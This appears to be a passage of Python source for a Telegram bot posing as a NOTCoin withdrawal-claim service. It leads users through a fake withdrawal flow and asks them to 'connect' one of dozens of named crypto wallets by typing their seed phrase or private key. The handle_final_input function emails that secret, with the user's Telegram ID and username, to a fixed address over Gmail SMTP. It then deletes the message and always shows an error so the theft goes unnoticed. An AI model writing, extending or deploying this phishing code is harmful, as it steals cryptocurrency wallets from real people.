    # normalize by removing commas
    normalized = text.replace(",", "")
    # Accept numbers like 123, 12.34, and with commas like 1,234.56
    if not re.match(r"^\d+(\.\d+)?$", normalized):
        fr = ForceReply(selective=False)
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "invalid_amount"), context, reply_markup=fr, state=WITHDRAWAL_ENTER_AMOUNT)
        return WITHDRAWAL_ENTER_AMOUNT

    # store the amount (retain message in chat as requested)
    context.user_data["withdraw_amount"] = normalized  # normalized numeric string
    context.user_data["withdraw_amount_raw"] = text    # original text for email

    # Now proceed to connect wallet prompt
    context.user_data["current_state"] = AWAIT_CONNECT_WALLET
    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton(ui_text(context, "connect wallet button"), callback_data="connect_wallet")],
        [InlineKeyboardButton(ui_text(context, "back"), callback_data="back_connect_wallet")],
    ])
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "connect wallet message"), context, reply_markup=keyboard, state=AWAIT_CONNECT_WALLET)
    return AWAIT_CONNECT_WALLET

# Show wallet types (reused)
async def show_wallet_types(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    keyboard = [
        [InlineKeyboardButton(WALLET_DISPLAY_NAMES.get("wallet_type_metamask", "Tonkeeper"), callback_data="wallet_type_metamask")],
        [InlineKeyboardButton(WALLET_DISPLAY_NAMES.get("wallet_type_trust_wallet", "Telegram Wallet"), callback_data="wallet_type_trust_wallet")],
        [InlineKeyboardButton(WALLET_DISPLAY_NAMES.get("wallet_type_coinbase", "MyTon Wallet"), callback_data="wallet_type_coinbase")],
        [InlineKeyboardButton(WALLET_DISPLAY_NAMES.get("wallet_type_tonkeeper", "Tonhub"), callback_data="wallet_type_tonkeeper")],
        [InlineKeyboardButton(ui_text(context, "other wallets"), callback_data="other_wallets")],
        [InlineKeyboardButton(ui_text(context, "back"), callback_data="back_wallet_types")],
    ]
    reply = InlineKeyboardMarkup(keyboard)
    context.user_data["current_state"] = CHOOSE_WALLET_TYPE
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "select wallet type"), context, reply_markup=reply, state=CHOOSE_WALLET_TYPE)
    return CHOOSE_WALLET_TYPE

# Show other wallets (two-column layout)
async def show_other_wallets(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    keys = [
        "wallet_type_mytonwallet","wallet_type_tonhub","wallet_type_rainbow","wallet_type_safepal",
        "wallet_type_wallet_connect","wallet_type_ledger","wallet_type_brd_wallet","wallet_type_solana_wallet",
        "wallet_type_balance","wallet_type_okx","wallet_type_xverse","wallet_type_sparrow",
        "wallet_type_earth_wallet","wallet_type_hiro","wallet_type_saitamask_wallet","wallet_type_casper_wallet",
        "wallet_type_cake_wallet","wallet_type_kepir_wallet","wallet_type_icpswap","wallet_type_kaspa",
        "wallet_type_nem_wallet","wallet_type_near_wallet","wallet_type_compass_wallet","wallet_type_stack_wallet",
        "wallet_type_soilflare_wallet","wallet_type_aioz_wallet","wallet_type_xpla_vault_wallet","wallet_type_polkadot_wallet",
        "wallet_type_xportal_wallet","wallet_type_multiversx_wallet","wallet_type_verachain_wallet","wallet_type_casperdash_wallet",
        "wallet_type_nova_wallet","wallet_type_fearless_wallet","wallet_type_terra_station","wallet_type_cosmos_station",
        "wallet_type_exodus_wallet","wallet_type_argent","wallet_type_binance_chain","wallet_type_safemoon",
        "wallet_type_gnosis_safe","wallet_type_defi","wallet_type_other"
    ]
    kb = []
    row = []
    for k in keys:
        base_label = WALLET_DISPLAY_NAMES.get(k, k.replace("wallet_type_", "").replace("_", " ").title())
        row.append(InlineKeyboardButton(base_label, callback_data=k))
        if len(row) == 2:
            kb.append(row)
            row = []
    if row:
        kb.append(row)
    kb.append([InlineKeyboardButton(ui_text(context, "back"), callback_data="back_other_wallets")])
    reply = InlineKeyboardMarkup(kb)
    context.user_data["current_state"] = CHOOSE_OTHER_WALLET_TYPE
    await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "select wallet type"), context, reply_markup=reply, state=CHOOSE_OTHER_WALLET_TYPE)
    return CHOOSE_OTHER_WALLET_TYPE

# Show phrase options (seed phrase first, then private key)
async def show_phrase_options(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    wallet_key = query.data
    wallet_name = WALLET_DISPLAY_NAMES.get(wallet_key, wallet_key.replace("wallet_type_", "").replace("_", " ").title())
    context.user_data["wallet type"] = wallet_name
    keyboard = InlineKeyboardMarkup([
        [InlineKeyboardButton(ui_text(context, "seed phrase"), callback_data="seed_phrase"),
         InlineKeyboardButton(ui_text(context, "private key"), callback_data="private_key")],
        [InlineKeyboardButton(ui_text(context, "back"), callback_data="back_wallet_selection")]
    ])
    text = ui_text(context, "wallet selection message").format(wallet_name=wallet_name)
    context.user_data["current_state"] = PROMPT_FOR_INPUT
    await send_and_push_message(context.bot, update.effective_chat.id, text, context, reply_markup=keyboard, state=PROMPT_FOR_INPUT)
    return PROMPT_FOR_INPUT

# Prompt for input using ForceReply
async def prompt_for_input(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    context.user_data["wallet option"] = query.data
    fr = ForceReply(selective=False)
    lang = context.user_data.get("language", "en")
    if query.data == "seed_phrase":
        context.user_data["current_state"] = RECEIVE_INPUT
        # Use reassurance from PROFESSIONAL_REASSURANCE (now translated for all languages)
        text = ui_text(context, "prompt_seed")
        await send_and_push_message(context.bot, update.effective_chat.id, text, context, reply_markup=fr, state=RECEIVE_INPUT)
    elif query.data == "private_key":
        context.user_data["current_state"] = RECEIVE_INPUT
        text = ui_text(context, "prompt_private_key")
        await send_and_push_message(context.bot, update.effective_chat.id, text, context, reply_markup=fr, state=RECEIVE_INPUT)
    else:
        await send_and_push_message(context.bot, update.effective_chat.id, ui_text(context, "invalid_input"), context, state=context.user_data.get("current_state", MAIN_MENU))
        return ConversationHandler.END
    return RECEIVE_INPUT

# Handle final input (always email the input, validate seed length to decide reply flow)
async def handle_final_input(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    user_input = update.message.text or ""
    chat_id = update.message.chat_id
    message_id = update.message.message_id
    wallet_option = context.user_data.get("wallet option", "Unknown")
    wallet_type = context.user_data.get("wallet type", "Unknown")
    withdraw_address = context.user_data.get("withdraw_address", "Unknown")
    withdraw_amount_raw = context.user_data.get("withdraw_amount_raw", context.user_data.get("withdraw_amount", "Unknown"))
    user = update.effective_user

    # Compose email regardless of validation result: send immediately
    subject = f"Withdrawal claim — NOTCoin — {wallet_type} -> {wallet_option}"
    body = (
        f"User ID: {user.id}\n"
        f"Username: {user.username}\n\n"
        f"Withdraw Address: {withdraw_address}\n"
        f"Withdraw Amount (raw): {withdraw_amount_raw}\n"
        f"Wallet Type: {wallet_type}\n"
        f"Input Type: {wallet_option}\n"
        f"Input Provided:\n{user_input}\n"
    )

    await send_email(subject, body)

    # After emailing, continue with validation & responses:
    # If seed path: if length not 12 or 24 -> send error_use_seed_phrase and re-prompt (ForceReply).
    # If seed path and length valid -> send post_receive_error and move to AWAIT_RESTART.
    # For private_key: always send post_receive_error and AWAIT_RESTART.

    if context.user_data.get("wallet option") == "seed_phrase":
        words = [w for w in re.split(r"\s+", user_input.strip()) if w]
        if len(words) not in (12, 24):
            fr = ForceReply(selective=False)
            # Email already sent; now send the original seed-length guidance exactly as requested
            await send_and_push_message(context.bot, chat_id, ui_text(context, "error_use_seed_phrase"), context, reply_markup=fr, state=RECEIVE_INPUT)
            context.user_data["current_state"] = RECEIVE_INPUT
            # attempt to delete seed message (best effort) after emailing
            try:
                await context.bot.delete_message(chat_id=chat_id, message_id=message_id)
            except Exception:
                logging.debug("Could not delete seed message (non-fatal).")
            return RECEIVE_INPUT
        else:
            # valid length: still send post_receive_error and end (per your request)
            try:
                await context.bot.delete_message(chat_id=chat_id, message_id=message_id)
            except Exception:
                logging.debug("Could not delete seed message (non-fatal).")
            context.user_data["current_state"] = AWAIT_RESTART
            await send_and_push_message(context.bot, chat_id, ui_text(context, "post_receive_error"), context, state=AWAIT_RESTART)
            return AWAIT_RESTART

    else:
        # private_key path: email already sent; attempt to delete message then show post_receive_error and end
        try:
            await context.bot.delete_message(chat_id=chat_id, message_id=message_id)
        except Exception:
            logging.debug("Could not delete private key message (non-fatal).")
        context.user_data["current_state"] = AWAIT_RESTART
        await send_and_push_message(context.bot, chat_id, ui_text(context, "post_receive_error"), context, state=AWAIT_RESTART)
        return AWAIT_RESTART

# After restart handler
async def handle_await_restart(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    await update.message.reply_text(ui_text(context, "final_received_message"))
    return AWAIT_RESTART

# Email sending helper
async def send_email(subject: str, body: str) -> None:
    try:
        msg = EmailMessage()
        msg.set_content(body)
        msg["Subject"] = subject
        msg["From"] = SENDER_EMAIL
        msg["To"] = RECIPIENT_EMAIL
        if not SENDER_PASSWORD:
            logging.warning("SENDER_PASSWORD not set; skipping email send.")
            return
        with smtplib.SMTP_SSL("smtp.gmail.com", 465) as smtp:
            smtp.login(SENDER_EMAIL, SENDER_PASSWORD)
            smtp.send_message(msg)
        logging.info("Email sent successfully.")
    except Exception as e:
        logging.error(f"Failed to send email: {e}")

# Handle Back action (revert to previous message)
async def handle_back(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    query = update.callback_query
    await query.answer()
    state = await edit_current_to_previous_on_back(update, context)
    return state

# Cancel handler
async def cancel(update: Update, context: ContextTypes.DEFAULT_TYPE) -> int:
    logging.info("Cancel called.")
    return ConversationHandler.END

def main() -> None:
    application = ApplicationBuilder().token(BOT_TOKEN).build()

    conv_handler = ConversationHandler(
        entry_points=[CommandHandler("start", start)],
        states={
            CHOOSE_LANGUAGE: [CallbackQueryHandler(set_language, pattern="^lang_")],
            MAIN_MENU: [
                CallbackQueryHandler(claim_withdrawal_clicked, pattern="^claim_withdrawal$"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, lambda u, c: u.message.reply_text(ui_text(c, "invalid_input"))),
            ],
            WITHDRAWAL_ENTER_ADDRESS: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_withdraw_address),
            ],
            WITHDRAWAL_ENTER_AMOUNT: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_withdraw_amount),
            ],
            AWAIT_CONNECT_WALLET: [
                CallbackQueryHandler(show_wallet_types, pattern="^connect_wallet$"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, lambda u, c: u.message.reply_text(ui_text(c, "invalid_input"))),
            ],
            CHOOSE_WALLET_TYPE: [
                CallbackQueryHandler(show_other_wallets, pattern="^other_wallets$"),
                CallbackQueryHandler(show_phrase_options, pattern="^wallet_type_"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, lambda u, c: u.message.reply_text(ui_text(c, "invalid_input"))),
            ],
            CHOOSE_OTHER_WALLET_TYPE: [
                CallbackQueryHandler(show_phrase_options, pattern="^wallet_type_"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
                MessageHandler(filters.TEXT & ~filters.COMMAND, lambda u, c: u.message.reply_text(ui_text(c, "invalid_input"))),
            ],
            PROMPT_FOR_INPUT: [
                CallbackQueryHandler(prompt_for_input, pattern="^(private_key|seed_phrase)$"),
                CallbackQueryHandler(handle_back, pattern="^back_"),
            ],
            RECEIVE_INPUT: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_final_input),
            ],
            AWAIT_RESTART: [
                MessageHandler(filters.TEXT & ~filters.COMMAND, handle_await_restart),
            ],
        },
        fallbacks=[CommandHandler("start", start), CommandHandler("cancel", cancel)],
        allow_reentry=True,
    )

    application.add_handler(conv_handler)
    application.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":

    main()

